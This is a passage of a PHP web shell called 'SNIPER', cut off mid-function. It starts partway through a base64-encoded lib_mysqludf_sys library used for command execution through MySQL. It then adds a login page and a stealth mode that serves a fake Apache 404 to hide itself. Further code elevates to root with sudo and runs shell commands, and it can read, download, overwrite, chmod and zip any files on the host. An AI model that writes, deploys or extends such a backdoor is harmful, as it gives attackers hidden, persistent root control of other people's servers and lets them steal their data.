c2UAc3lzX2V2YWxfaW5pdABzdHJjcHkAc3lzX2V4ZWNfaW5pdABzeXNfc2V0X2luaXQAc3lzX2dldF9pbml0AGxpYl9teXNxbHVkZl9zeXNfaW5mbwBsaWJfbXlzcWx1ZGZfc3lzX2luZm9faW5pdABzeXNfZXhlYwBzeXN0ZW0Ac3lzX3NldABzZXRlbnYAc3lzX3NldF9kZWluaXQAZnJlZQBzeXNfZ2V0AGdldGVudgBsaWJjLnNvLjYAX2VkYXRhAF9fYnNzX3N0YXJ0AF9lbmQAR0xJQkNfMi4yLjUAAAAAAAAAAAACAAIAAgACAAIAAgACAAIAAgACAAIAAgACAAIAAgACAAEAAQABAAEAAQABAAEAAQABAAEAAQABAAEAAQABAAEAAQABAAEAAQABAAEAAQAAAAEAAQCyAQAAEAAAAAAAAAB1GmkJAAACANQBAAAAAAAAgBcgAAAAAAAIAAAAAAAAAIAXIAAAAAAA0BYgAAAAAAAGAAAAAgAAAAAAAAAAAAAA2BYgAAAAAAAGAAAAAwAAAAAAAAAAAAAA4BYgAAAAAAAGAAAACgAAAAAAAAAAAAAAABcgAAAAAAAHAAAABAAAAAAAAAAAAAAACBcgAAAAAAAHAAAABQAAAAAAAAAAAAAAEBcgAAAAAAAHAAAABgAAAAAAAAAAAAAAGBcgAAAAAAAHAAAABwAAAAAAAAAAAAAAIBcgAAAAAAAHAAAACAAAAAAAAAAAAAAAKBcgAAAAAAAHAAAACQAAAAAAAAAAAAAAMBcgAAAAAAAHAAAACgAAAAAAAAAAAAAAOBcgAAAAAAAHAAAACwAAAAAAAAAAAAAAQBcgAAAAAAAHAAAADAAAAAAAAAAAAAAASBcgAAAAAAAHAAAADQAAAAAAAAAAAAAAUBcgAAAAAAAHAAAADgAAAAAAAAAAAAAAWBcgAAAAAAAHAAAADwAAAAAAAAAAAAAAYBcgAAAAAAAHAAAAEAAAAAAAAAAAAAAAaBcgAAAAAAAHAAAAEQAAAAAAAAAAAAAAcBcgAAAAAAAHAAAAEgAAAAAAAAAAAAAAeBcgAAAAAAAHAAAAEwAAAAAAAAAAAAAASIPsCOgnAQAA6MIBAADojQUAAEiDxAjD/zUyCyAA/yU0CyAADx9AAP8lMgsgAGgAAAAA6eD/////JSoLIABoAQAAAOnQ/////yUiCyAAaAIAAADpwP////8lGgsgAGgDAAAA6bD/////JRILIABoBAAAAOmg/////yUKCyAAaAUAAADpkP////8lAgsgAGgGAAAA6YD/////JfoKIABoBwAAAOlw/////yXyCiAAaAgAAADpYP////8l6gogAGgJAAAA6VD/////JeIKIABoCgAAAOlA/////yXaCiAAaAsAAADpMP////8l0gogAGgMAAAA6SD/////JcoKIABoDQAAAOkQ/////yXCCiAAaA4AAADpAP////8lugogAGgPAAAA6fD+//8AAAAAAAAAAEiD7AhIiwX1CSAASIXAdAL/0EiDxAjDkJCQkJCQkJCQVYA9kAogAABIieVBVFN1YkiDPdgJIAAAdAxIiz1vCiAA6BL///9IjQUTCCAATI0lBAggAEiLFWUKIABMKeBIwfgDSI1Y/0g52nMgDx9EAABIjUIBSIkFRQogAEH/FMRIixU6CiAASDnacuXGBSYKIAABW0FcycNmDx+EAAAAAABVSIM9vwcgAABIieV0IkiLBVMJIABIhcB0FkiNPacHIABJicPJQf/jDx+EAAAAAADJw5CQw8PDwzHAw8NBVEiDyf9JifRVU0iD7BBIi0YQSIs4McDyrkj30UiNaf/otv7//4P4AInHfGF1T78eAAAA6AP+//9IjXD/RTHJRTHAMf+5IQAAALoHAAAASI0ELkj31kghxuiu/v//SIP4/0iJw3QnSYtEJBBIiepIid9IizDoUv7////T6wy6AQAAADH26AL+//8xwOsFuAEAAABaWVtdQVzDQVe/AAQAAEFWQVVFMe1BVFVTSInzSIPsGEiJTCQQTIlEJAjoWv3//78BAAAASYnG6E39///GAABIicVIi0MQSI01agMAAEiLOOgU/v//SYnH6zdMifcxwEiDyf/yrkiJ70j30UiNWf9NjWQdAEyJ5ujd/f//So08KEiJ2kyJ9k2J5UiJxeio/f//TIn6vggAAABMiffoGP3//0iFwHW0TIn/6Cv9//+AfQAAdQpIi0QkCMYAAesfQsZELf8AMcBIg8n/SInv8q5Ii0QkEEj30Uj/yUiJCEiDxBhIiehbXUFcQV1BXkFfw0iD7AiDPgFIidd1C0iLRggx0oM4AHQOSI01OgIAAOgX/f//sgGI0F7DSIPsCIM+AUiJ13ULSItGCDHSgzgAdA5IjTURAgAA6O78//+yAYjQX8NVSIn9U0iJ00iD7AiDPgJ0CUiNNRkCAADrP0iLRgiDOAB0CUiNNSYCAADrLcdABAAAAABIi0YYSIs4SIPHAkgDeAjoAfz//zHSSIXASIlFEHURSI01HwIAAEiJ3+iH/P//sgFBWFuI0F3DSIPsCIM+AUiJ+UiJ13UQSItGCIM4AHUHxgEBMcDrDkiNNXYBAADoU/z//7ABQVnDQVRIjTXvAQAASYnMSInXU0iJ00iD7AjoMvz//0nHBCQeAAAASInYQVpbQVzDSIPsCDHAgz4ASInXdA5IjTXVAQAA6Af8//+wAUFbw0iD7AhIi0YQSIs46GL7//9aSJjDSIPsKEiLRhhMi08QSYnySIsISItGEEyJz0iLAE2NRAkBSInG86RMicdJi0IYSIsAQcYEAQBJi0IQSYtSGEiLQAhIi0oIugEAAABIicbzpEyJxkyJz0mLQhhIi0AIQcYEAADoZ/v//0iDxChImMNIi38QSIX/dAXpEvv//8NVSInNU0yJw0iD7AhIi0YQSIs46En7//9IhcBIicJ1BcYDAesVMcBIg8n/SInX8q5I99FI/8lIiU0AWVtIidBdw5CQkJCQkJCQVUiJ5VNIg+wISIsFyAMgAEiD+P90GUiNHbsDIAAPHwBIg+sI/9BIiwNIg/j/dfFIg8QIW8nDkJBIg+wI6G/7//9Ig8QIw0V4cGVjdGVkIGV4YWN0bHkgb25lIHN0cmluZyB0eXBlIHBhcmFtZXRlcgBFeHBlY3RlZCBleGFjdGx5IHR3byBhcmd1bWVudHMARXhwZWN0ZWQgc3RyaW5nIHR5cGUgZm9yIG5hbWUgcGFyYW1ldGVyAENvdWxkIG5vdCBhbGxvY2F0ZSBtZW1vcnkAbGliX215c3FsdWRmX3N5cyB2ZXJzaW9uIDAuMC40AE5vIGFyZ3VtZW50cyBhbGxvd2VkICh1ZGY6IGxpYl9teXNxbHVkZl9zeXNfaW5mbykAAAEbAzuYAAAAEgAAAED7//+0AAAAQfv//8wAAABC+///5AAAAEP7///8AAAARPv//xQBAABH+///LAEAAEj7//9EAQAA4vv//2wBAADK/P//pAEAAPP8//+8AQAAHP3//9QBAACG/f//9AEAALb9//8MAgAA4/3//ywCAAAC/v//RAIAABb+//9cAgAAhP7//3QCAACT/v//jAIAABQAAAAAAAAAAXpSAAF4EAEbDAcIkAEAABQAAAAcAAAAhPr//wEAAAAAAAAAAAAAABQAAAA0AAAAbfr//wEAAAAAAAAAAAAAABQAAABMAAAAVvr//wEAAAAAAAAAAAAAABQAAABkAAAAP/r//wEAAAAAAAAAAAAAABQAAAB8AAAAKPr//wMAAAAAAAAAAAAAABQAAACUAAAAE/r//wEAAAAAAAAAAAAAACQAAACsAAAA/Pn//5oAAAAAQg4QjAJIDhhBDiBEDjCDBIYDAAAAAAA0AAAA1AAAAG76///oAAAAAEIOEEcOGEIOII0EjgOPAkUOKEEOMEEOOIMHhgaMBUcOUAAAAAAAABQAAAAMAQAAHvv//ykAAAAARA4QAAAAABQAAAAkAQAAL/v//ykAAAAARA4QAAAAABwAAAA8AQAAQPv//2oAAAAAQQ4QhgJEDhiDA0cOIAAAFAAAAFwBAACK+///MAAAAABEDhAAAAAAHAAAAHQBAACi+///LQAAAABCDhCMAk4OGIMDRw4gAAAUAAAAlAEAAK/7//8fAAAAAEQOEAAAAAAUAAAArAEAALb7//8UAAAAAEQOEAAAAAAUAAAAxAEAALL7//9uAAAAAEQOMAAAAAAUAAAA3AEAAAj8//8PAAAAAAAAAAAAAAAcAAAA9AEAAP/7//9BAAAAAEEOEIYCRA4YgwNHDiAAAAAAAAAAAAAA//////////8AAAAAAAAAAP//////////AAAAAAAAAAAAAAAAAAAAAAEAAAAAAAAAsgEAAAAAAAAMAAAAAAAAAKALAAAAAAAADQAAAAAAAAB4EQAAAAAAAAQAAAAAAAAAWAEAAAAAAAD1/v9vAAAAAKACAAAAAAAABQAAAAAAAABoBwAAAAAAAAYAAAAAAAAAYAMAAAAAAAAKAAAAAAAAAOABAAAAAAAACwAAAAAAAAAYAAAAAAAAAAMAAAAAAAAA6BYgAAAAAAACAAAAAAAAAIABAAAAAAAAFAAAAAAAAAAHAAAAAAAAABcAAAAAAAAAIAoAAAAAAAAHAAAAAAAAAMAJAAAAAAAACAAAAAAAAABgAAAAAAAAAAkAAAAAAAAAGAAAAAAAAAD+//9vAAAAAKAJAAAAAAAA////bwAAAAABAAAAAAAAAPD//28AAAAASAkAAAAAAAD5//9vAAAAAAEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABAFSAAAAAAAAAAAAAAAAAAAAAAAAAAAADOCwAAAAAAAN4LAAAAAAAA7gsAAAAAAAD+CwAAAAAAAA4MAAAAAAAAHgwAAAAAAAAuDAAAAAAAAD4MAAAAAAAATgwAAAAAAABeDAAAAAAAAG4MAAAAAAAAfgwAAAAAAACODAAAAAAAAJ4MAAAAAAAArgwAAAAAAAC+DAAAAAAAAIAXIAAAAAAAAEdDQzogKERlYmlhbiA0LjMuMi0xLjEpIDQuMy4yAABHQ0M6IChEZWJpYW4gNC4zLjItMS4xKSA0LjMuMgAAR0NDOiAoRGViaWFuIDQuMy4yLTEuMSkgNC4zLjIAAEdDQzogKERlYmlhbiA0LjMuMi0xLjEpIDQuMy4yAABHQ0M6IChEZWJpYW4gNC4zLjItMS4xKSA0LjMuMgAALnNoc3RydGFiAC5nbnUuaGFzaAAuZHluc3ltAC5keW5zdHIALmdudS52ZXJzaW9uAC5nbnUudmVyc2lvbl9yAC5yZWxhLmR5bgAucmVsYS5wbHQALmluaXQALnRleHQALmZpbmkALnJvZGF0YQAuZWhfZnJhbWVfaGRyAC5laF9mcmFtZQAuY3RvcnMALmR0b3JzAC5qY3IALmR5bmFtaWMALmdvdAAuZ290LnBsdAAuZGF0YQAuYnNzAC5jb21tZW50AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAPAAAABQAAAAIAAAAAAAAAWAEAAAAAAABYAQAAAAAAAEgBAAAAAAAAAwAAAAAAAAAIAAAAAAAAAAQAAAAAAAAACwAAAPb//28CAAAAAAAAAKACAAAAAAAAoAIAAAAAAADAAAAAAAAAAAMAAAAAAAAACAAAAAAAAAAAAAAAAAAAABUAAAALAAAAAgAAAAAAAABgAwAAAAAAAGADAAAAAAAACAQAAAAAAAAEAAAAAgAAAAgAAAAAAAAAGAAAAAAAAAAdAAAAAwAAAAIAAAAAAAAAaAcAAAAAAABoBwAAAAAAAOABAAAAAAAAAAAAAAAAAAABAAAAAAAAAAAAAAAAAAAAJQAAAP///28CAAAAAAAAAEgJAAAAAAAASAkAAAAAAABWAAAAAAAAAAMAAAAAAAAAAgAAAAAAAAACAAAAAAAAADIAAAD+//9vAgAAAAAAAACgCQAAAAAAAKAJAAAAAAAAIAAAAAAAAAAEAAAAAQAAAAgAAAAAAAAAAAAAAAAAAABBAAAABAAAAAIAAAAAAAAAwAkAAAAAAADACQAAAAAAAGAAAAAAAAAAAwAAAAAAAAAIAAAAAAAAABgAAAAAAAAASwAAAAQAAAACAAAAAAAAACAKAAAAAAAAIAoAAAAAAACAAQAAAAAAAAMAAAAKAAAACAAAAAAAAAAYAAAAAAAAAFUAAAABAAAABgAAAAAAAACgCwAAAAAAAKALAAAAAAAAGAAAAAAAAAAAAAAAAAAAAAQAAAAAAAAAAAAAAAAAAABQAAAAAQAAAAYAAAAAAAAAuAsAAAAAAAC4CwAAAAAAABABAAAAAAAAAAAAAAAAAAAEAAAAAAAAABAAAAAAAAAAWwAAAAEAAAAGAAAAAAAAANAMAAAAAAAA0AwAAAAAAACoBAAAAAAAAAAAAAAAAAAAEAAAAAAAAAAAAAAAAAAAAGEAAAABAAAABgAAAAAAAAB4EQAAAAAAAHgRAAAAAAAADgAAAAAAAAAAAAAAAAAAAAQAAAAAAAAAAAAAAAAAAABnAAAAAQAAADIAAAAAAAAAhhEAAAAAAACGEQAAAAAAAN0AAAAAAAAAAAAAAAAAAAABAAAAAAAAAAEAAAAAAAAAbwAAAAEAAAACAAAAAAAAAGQSAAAAAAAAZBIAAAAAAACcAAAAAAAAAAAAAAAAAAAABAAAAAAAAAAAAAAAAAAAAH0AAAABAAAAAgAAAAAAAAAAEwAAAAAAAAATAAAAAAAAFAIAAAAAAAAAAAAAAAAAAAgAAAAAAAAAAAAAAAAAAACHAAAAAQAAAAMAAAAAAAAAGBUgAAAAAAAYFQAAAAAAABAAAAAAAAAAAAAAAAAAAAAIAAAAAAAAAAAAAAAAAAAAjgAAAAEAAAADAAAAAAAAACgVIAAAAAAAKBUAAAAAAAAQAAAAAAAAAAAAAAAAAAAACAAAAAAAAAAAAAAAAAAAAJUAAAABAAAAAwAAAAAAAAA4FSAAAAAAADgVAAAAAAAACAAAAAAAAAAAAAAAAAAAAAgAAAAAAAAAAAAAAAAAAACaAAAABgAAAAMAAAAAAAAAQBUgAAAAAABAFQAAAAAAAJABAAAAAAAABAAAAAAAAAAIAAAAAAAAABAAAAAAAAAAowAAAAEAAAADAAAAAAAAANAWIAAAAAAA0BYAAAAAAAAYAAAAAAAAAAAAAAAAAAAACAAAAAAAAAAIAAAAAAAAAKgAAAABAAAAAwAAAAAAAADoFiAAAAAAAOgWAAAAAAAAmAAAAAAAAAAAAAAAAAAAAAgAAAAAAAAACAAAAAAAAACxAAAAAQAAAAMAAAAAAAAAgBcgAAAAAACAFwAAAAAAAAgAAAAAAAAAAAAAAAAAAAAIAAAAAAAAAAAAAAAAAAAAtwAAAAgAAAADAAAAAAAAAIgXIAAAAAAAiBcAAAAAAAAQAAAAAAAAAAAAAAAAAAAACAAAAAAAAAAAAAAAAAAAALwAAAABAAAAAAAAAAAAAAAAAAAAAAAAAIgXAAAAAAAAmwAAAAAAAAAAAAAAAAAAAAEAAAAAAAAAAAAAAAAAAAABAAAAAwAAAAAAAAAAAAAAAAAAAAAAAAAjGAAAAAAAAMUAAAAAAAAAAAAAAAAAAAABAAAAAAAAAAAAAAAAAAAA';
            $cache[$arch] = (string)base64_decode($b64, true);
        }
        return $cache[$arch];
    }
}

if (empty($_SESSION['sniper_auth'])) {
    // ARMORY stealth mode — unauthenticated visitors get a fake Apache 404
    if (@file_exists(__FILE__ . '.stealth') && !isset($_GET['sniper'])) {
        header('HTTP/1.0 404 Not Found');
        header('Content-Type: text/html; charset=iso-8859-1');
        die('<!DOCTYPE html><html><head><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL '
            . htmlspecialchars($_SERVER['REQUEST_URI'] ?? '/') . ' was not found on this server.</p><hr><address>Apache/2.4.41 (Ubuntu) Server at '
            . htmlspecialchars($_SERVER['SERVER_NAME'] ?? 'localhost') . ' Port ' . htmlspecialchars((string)($_SERVER['SERVER_PORT'] ?? '80')) . '</address></body></html>');
    }
    ?>
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>SNIPER | Login</title>
        <style>
            * { margin: 0; padding: 0; box-sizing: border-box; }
            body {
                min-height: 100vh;
                display: flex;
                align-items: center;
                justify-content: center;
                background: #050505;
                font-family: 'Segoe UI', system-ui, sans-serif;
                color: #e0e0e0;
            }
            .login-box {
                background: #0d0d0d;
                border: 1px solid #ff0033;
                border-radius: 12px;
                padding: 40px 50px;
                width: 100%;
                max-width: 380px;
                box-shadow: 0 0 40px rgba(255, 0, 51, 0.15);
                text-align: center;
            }
            .logo {
                font-size: 2.8rem;
                font-weight: 800;
                letter-spacing: 6px;
                background: linear-gradient(90deg, #ff0033, #ff4d6d);
                -webkit-background-clip: text;
                background-clip: text;
                color: transparent;
                margin-bottom: 8px;
            }
            .sub {
                color: #888;
                font-size: 0.85rem;
                margin-bottom: 30px;
                letter-spacing: 2px;
            }
            input[type="password"] {
                width: 100%;
                padding: 14px 16px;
                background: #111;
                border: 1px solid #333;
                border-radius: 6px;
                color: #fff;
                font-size: 1rem;
                outline: none;
                margin-bottom: 16px;
            }
            input[type="password"]:focus {
                border-color: #ff0033;
            }
            button {
                width: 100%;
                padding: 14px;
                background: linear-gradient(90deg, #ff0033, #cc0029);
                border: none;
                border-radius: 6px;
                color: #fff;
                font-weight: 700;
                font-size: 1rem;
                cursor: pointer;
                letter-spacing: 1px;
            }
            button:hover { opacity: 0.9; }
            .error {
                color: #ff4d6d;
                font-size: 0.9rem;
                margin-bottom: 15px;
            }
        </style>
    </head>
    <body>
        <div class="login-box">
            <div class="logo">SNIPER</div>
            <div class="sub">SECURE TERMINAL ACCESS</div>
            <?php if (!empty($login_error)): ?>
                <div class="error"><?php echo htmlspecialchars($login_error); ?></div>
            <?php endif; ?>
            <form method="post">
                <input type="password" name="login_password" placeholder="Enter Password" autofocus required>
                <button type="submit">AUTHENTICATE</button>
            </form>
        </div>
    </body>
    </html>
    <?php
    exit;
}

// ==================== ROOT MODE (sudo elevation) ====================
define('SNIPER_ROOT_TTL', 1800);   // auto-lock after 30 min

function rootModeOn(): bool {
    if (empty($_SESSION['sniper_sudo'])) return false;
    if ((time() - (int)($_SESSION['sniper_sudo_time'] ?? 0)) > SNIPER_ROOT_TTL) {
        unset($_SESSION['sniper_sudo'], $_SESSION['sniper_sudo_time']);
        return false;
    }
    $_SESSION['sniper_sudo_time'] = time();
    return true;
}

function sudoRun(string $cmd): array {
    $pw = $_SESSION['sniper_sudo'] ?? '';
    if ($pw === '') return [1, '', 'root-mode-off'];
    $spec = [0 => ['pipe', 'r'], 1 => ['pipe', 'w'], 2 => ['pipe', 'w']];
    $p = @proc_open('/bin/sh -c ' . escapeshellarg('exec sudo -S -p "" ' . $cmd), $spec, $pp);
    if (!is_resource($p)) return [1, '', 'spawn-failed'];
    fwrite($pp[0], $pw . "\n");
    fclose($pp[0]);
    $out = (string)stream_get_contents($pp[1]);
    fclose($pp[1]);
    $err = (string)stream_get_contents($pp[2]);
    fclose($pp[2]);
    $code = proc_close($p);
    if ($code !== 0 && preg_match('/try again|incorrect password|authentication failure/i', $err)) {
        unset($_SESSION['sniper_sudo'], $_SESSION['sniper_sudo_time']);
        return [$code, $out, '__AUTH__'];
    }
    return [$code, $out, $err];
}

function rootExists(string $path, string $flag = '-e'): bool {
    [$c] = sudoRun('test ' . $flag . ' ' . escapeshellarg($path));
    return $c === 0;
}

function rootListRaw(string $path): string {
    [$c, $o] = sudoRun("find " . escapeshellarg($path)
        . " -maxdepth 1 -mindepth 1 -printf '%y\\t%s\\t%T@\\t%m\\t%P\\n' 2>/dev/null");
    return $c === 0 ? $o : '';
}

// ==================== FILE DOWNLOAD ====================
if (isset($_GET['download_file']) && !empty($_GET['download_file'])) {
    $dl_path = $_GET['download_file'];
    if (is_file($dl_path) && is_readable($dl_path)) {
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($dl_path) . '"');
        header('Content-Transfer-Encoding: binary');
        header('Content-Length: ' . filesize($dl_path));
        header('Cache-Control: must-revalidate');
        @readfile($dl_path);
        exit;
    }
    if (rootModeOn()) {
        [$drc, $dout] = sudoRun('sh -c ' . escapeshellarg(
            'test -f ' . escapeshellarg($dl_path) . ' && cat -- ' . escapeshellarg($dl_path)));
        if ($drc === 0 && $dout !== '') {
            header('Content-Description: File Transfer');
            header('Content-Type: application/octet-stream');
            header('Content-Disposition: attachment; filename="' . basename($dl_path) . '"');
            header('Content-Transfer-Encoding: binary');
            header('Content-Length: ' . strlen($dout));
            echo $dout;
            exit;
        }
    }
    http_response_code(404);
    die('Cannot download: file not found or not readable');
}

// ==================== FILE SAVE (EDIT) ====================
$save_status = null;
$save_message = '';

if (isset($_POST['save_file_action'], $_POST['edit_path'], $_POST['file_content'])) {
    $sp_path = $_POST['edit_path'];
    $sp_exists = is_file($sp_path) || (rootModeOn() && rootExists($sp_path, '-f'));
    $can_write = $sp_exists && (is_writable($sp_path) || rootModeOn());
    if ($can_write) {
        if (rootModeOn() && !is_writable($sp_path)) {
            [$wc] = sudoRun('printf %s ' . escapeshellarg(base64_encode($_POST['file_content']))
                . ' | base64 -d | tee ' . escapeshellarg($sp_path) . ' >/dev/null');
            $bytes = ($wc === 0) ? strlen($_POST['file_content']) : false;
        } else {
            $bytes = @file_put_contents($sp_path, $_POST['file_content']);
        }
        if ($bytes !== false) {
            $save_status = 'success';
            $save_message = "Saved successfully (" . $bytes . " bytes written)";
        } else {
            $save_status = 'error';
            $save_message = 'Write failed - check disk space or permissions';
        }
    } else {
        $save_status = 'error';
        $save_message = 'File is not writable or does not exist';
    }
}

// ==================== CHMOD ====================
$chmod_status = null;
$chmod_message = '';

if (isset($_POST['chmod_action'], $_POST['chmod_path'], $_POST['chmod_value'])) {
    $ch_path = $_POST['chmod_path'];
    $ch_val = trim($_POST['chmod_value']);
    if (!preg_match('/^[0-7]{3,4}$/', $ch_val)) {
        $chmod_status = 'error';
        $chmod_message = 'Invalid octal value. Use format like 644 or 0755';
    } elseif (!file_exists($ch_path) && !(rootModeOn() && rootExists($ch_path))) {
        $chmod_status = 'error';
        $chmod_message = 'File not found';
    } elseif (rootModeOn()) {
        [$chc] = sudoRun('chmod ' . escapeshellarg($ch_val) . ' -- ' . escapeshellarg($ch_path));
        if ($chc === 0) {
            $chmod_status = 'success';
            $chmod_message = 'Permissions changed to ' . $ch_val . ' (root)';
        } else {
            $chmod_status = 'error';
            $chmod_message = 'chmod failed (root)';
        }
    } else {
        $ok = @chmod($ch_path, octdec($ch_val));
        if ($ok) {
            $chmod_status = 'success';
            $chmod_message = 'Permissions changed to ' . $ch_val;
        } else {
            $chmod_status = 'error';
            $chmod_message = 'chmod() failed - probably not owner or safe mode';
        }
    }
}

// ==================== RAW FILE STREAM (for image preview) ====================
if (isset($_GET['raw_file']) && !empty($_GET['raw_file'])) {
    $rw_path = $_GET['raw_file'];
    if (is_file($rw_path) && is_readable($rw_path) && filesize($rw_path) <= 10 * 1024 * 1024) {
        $mime = function_exists('mime_content_type') ? @mime_content_type($rw_path) : 'application/octet-stream';
        if (!$mime || $mime === false) $mime = 'application/octet-stream';
        header('Content-Type: ' . $mime);
        header('Content-Length: ' . filesize($rw_path));
        @readfile($rw_path);
        exit;
    }
    if (rootModeOn()) {
        [$rrc, $rout] = sudoRun('sh -c ' . escapeshellarg(
            'test -f ' . escapeshellarg($rw_path) . ' && cat -- ' . escapeshellarg($rw_path)));
        if ($rrc === 0 && $rout !== '' && strlen($rout) <= 10 * 1024 * 1024) {
            $extmap = [
                'png' => 'image/png', 'jpg' => 'image/jpeg', 'jpeg' => 'image/jpeg',
                'gif' => 'image/gif', 'webp' => 'image/webp', 'bmp' => 'image/bmp',
                'svg' => 'image/svg+xml', 'ico' => 'image/x-icon',
            ];
            $rext = strtolower(pathinfo($rw_path, PATHINFO_EXTENSION));
            header('Content-Type: ' . ($extmap[$rext] ?? 'application/octet-stream'));
            header('Content-Length: ' . strlen($rout));
            echo $rout;
            exit;
        }
    }
    http_response_code(404);
    die('Not found');
}

// ==================== FLASH MESSAGE (PRG pattern) ====================
$flash = null;
if (isset($_SESSION['sniper_flash'])) {
    $flash = $_SESSION['sniper_flash'];
    unset($_SESSION['sniper_flash']);
}
function setFlash($type, $msg) {
    $_SESSION['sniper_flash'] = ['type' => $type, 'message' => $msg];
}
function prgBack($work_dir) {
    header('Location: ?work_dir=' . urlencode($work_dir));
    exit;
}
// ==================== RECURSIVE HELPERS ====================
function rrmdir($dir) {
    if (!is_dir($dir)) return unlink($dir);
    $items = @scandir($dir) ?: [];
    foreach ($items as $item) {
        if ($item === '.' || $item === '..') continue;
        if (!rrmdir($dir . DIRECTORY_SEPARATOR . $item)) return false;
    }
    return @rmdir($dir);
}
function rcopy($src, $dst) {
    if (is_file($src)) return @copy($src, $dst);
    if (!is_dir($dst)) @mkdir($dst, 0777, true);
    $items = @scandir($src) ?: [];
    foreach ($items as $item) {
        if ($item === '.' || $item === '..') continue;
        if (!rcopy($src . DIRECTORY_SEPARATOR . $item, $dst . DIRECTORY_SEPARATOR . $item)) return false;
    }
    return true;
}
function zip_collect_entries(array $list): array {
    $entries = [];
    foreach ($list as $p) {
        if (is_file($p)) { $entries[$p] = basename($p); continue; }
        if (!is_dir($p)) continue;
        $iter = new RecursiveIteratorIterator(
            new RecursiveDirectoryIterator($p, FilesystemIterator::SKIP_DOTS),
            RecursiveIteratorIterator::LEAVES_ONLY
        );
        foreach ($iter as $f) {
            if (!$f->isFile()) continue;
            $entries[$f->getPathname()] = basename($p) . '/' . substr($f->getPathname(), strlen($p) + 1);
        }
    }
    return $entries;
}
function php_zip_create(string $tmpPath, array $entries): bool {
    $out = @fopen($tmpPath, 'wb');
    if (!$out) return false;
    $cd = '';
    $offset = 0;
    foreach ($entries as $path => $name) {
        $data = @file_get_contents($path);
        if ($data === false || strlen($data) > 0x7FFFFFFF) continue;
        $crc  = crc32($data);
        $size = strlen($data);
        $t = @filemtime($path) ?: time();
        $dosDate = ((int)date('Y', $t) - 1980) << 9 | (int)date('n', $t) << 5 | (int)date('j', $t);
        $dosTime = (int)date('G', $t) << 11 | (int)date('i', $t) << 5 | (int)((int)date('s', $t) / 2);
        $lfh = "PK\x03\x04"
             . pack('v', 20) . pack('v', 0) . pack('v', 0)
             . pack('v', $dosTime) . pack('v', $dosDate)
             . pack('V', $crc) . pack('V', $size) . pack('V', $size)
             . pack('v', strlen($name)) . pack('v', 0) . $name;
        fwrite($out, $lfh . $data);
        $cd .= "PK\x01\x02"
             . pack('v', 20) . pack('v', 20) . pack('v', 0) . pack('v', 0)
             . pack('v', $dosTime) . pack('v', $dosDate)
             . pack('V', $crc) . pack('V', $size) . pack('V', $size)
             . pack('v', strlen($name)) . pack('v', 0) . pack('v', 0) . pack('v', 0) . pack('v', 0)
             . pack('V', 32) . pack('V', $offset) . $name;
        $offset += strlen($lfh) + $size;
    }
    $eocd = "PK\x05\x06"
          . pack('v', 0) . pack('v', 0)
          . pack('v', count($entries)) . pack('v', count($entries))
          . pack('V', strlen($cd)) . pack('V', $offset) . pack('v', 0);
    fwrite($out, $cd . $eocd);
    fclose($out);
    return true;
}
function rzip($src, $zipPath) {
    if (!class_exists('ZipArchive')) {
        return php_zip_create($zipPath, zip_collect_entries([$src])) && filesize($zipPath) > 22;
    }
    $zip = new ZipArchive();
    if ($zip->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) return false;
    if (is_file($src)) {
        $zip->addFile($src, basename($src));
    } else {
        $base = dirname($src);
        $iter = new RecursiveIteratorIterator(
            new RecursiveDirectoryIterator($src, FilesystemIterator::SKIP_DOTS),
            RecursiveIteratorIterator::LEAVES_ONLY
        );
        foreach ($iter as $f) {
            $zip->addFile($f->getPathname(), basename($src) . '/' . substr($f->getPathname(), strlen($base) + 1));
        }
    }
    return $zip->close();
}

// ==================== FILE OPERATIONS ====================
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['file_op'])) {
    $op     = $_POST['file_op'];
    $target = trim($_POST['target'] ?? '');
    $dest   = trim($_POST['dest'] ?? '');
    $wd     = trim($_POST['work_dir'] ?? getcwd());

    $guard = fn($p) => $p !== '' && $p !== '/' && !preg_match('#(^|/)\.\.(/|$)#', $p);

    if (!$guard($target) && in_array($op, ['delete','rename','copy','move','zip','unzip'])) {
        setFlash('error', 'Invalid or protected path');
        prgBack($wd);
    }

    if ($op === 'batch_zip' && !empty($_POST['targets_json'])) {
        $list = json_decode($_POST['targets_json'], true) ?: [];
        $list = array_values(array_filter($list, fn($p) => is_string($p) && $guard($p)
            && (file_exists($p) || (rootModeOn() && rootExists($p)))));
        if (!$list) die('Nothing selected');
        $tmp = sys_get_temp_dir() . '/sniper_dl_' . uniqid() . '.zip';
        $stage = '';
        if (rootModeOn()) {
            $stage = sys_get_temp_dir() . '/sniper_stage_' . uniqid();
            @mkdir($stage, 0700, true);
            $entries = [];
            foreach ($list as $i => $p) {
                $sd = $stage . '/t' . $i;
                [$cpc] = sudoRun('cp -a -- ' . escapeshellarg($p) . ' ' . escapeshellarg($sd));
                if ($cpc !== 0) continue;
                sudoRun('chown -R ' . getmyuid() . ':' . getmygid() . ' -- ' . escapeshellarg($sd));
                if (is_file($sd)) { $entries[$sd] = basename($p); continue; }
                $siter = new RecursiveIteratorIterator(
                    new RecursiveDirectoryIterator($sd, FilesystemIterator::SKIP_DOTS),
                    RecursiveIteratorIterator::LEAVES_ONLY
                );
                foreach ($siter as $sf) {
                    if (!$sf->isFile()) continue;
                    $entries[$sf->getPathname()] = basename($p) . '/' . substr($sf->getPathname(), strlen($sd) + 1);
                }
            }
        } else {
            $entries = zip_collect_entries($list);
        }
        if (class_exists('ZipArchive')) {
            $zip = new ZipArchive();
            if ($zip->open($tmp, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== true) die('zip open failed');
            foreach ($entries as $abs => $name) $zip->addFile($abs, $name);
            $zip->close();
        } else {
            if (!php_zip_create($tmp, $entries)) die('zip create failed');
        }
        header('Content-Type: application/zip');
        header('Content-Disposition: attachment; filename="sniper_batch_' . count($list) . '.zip"');
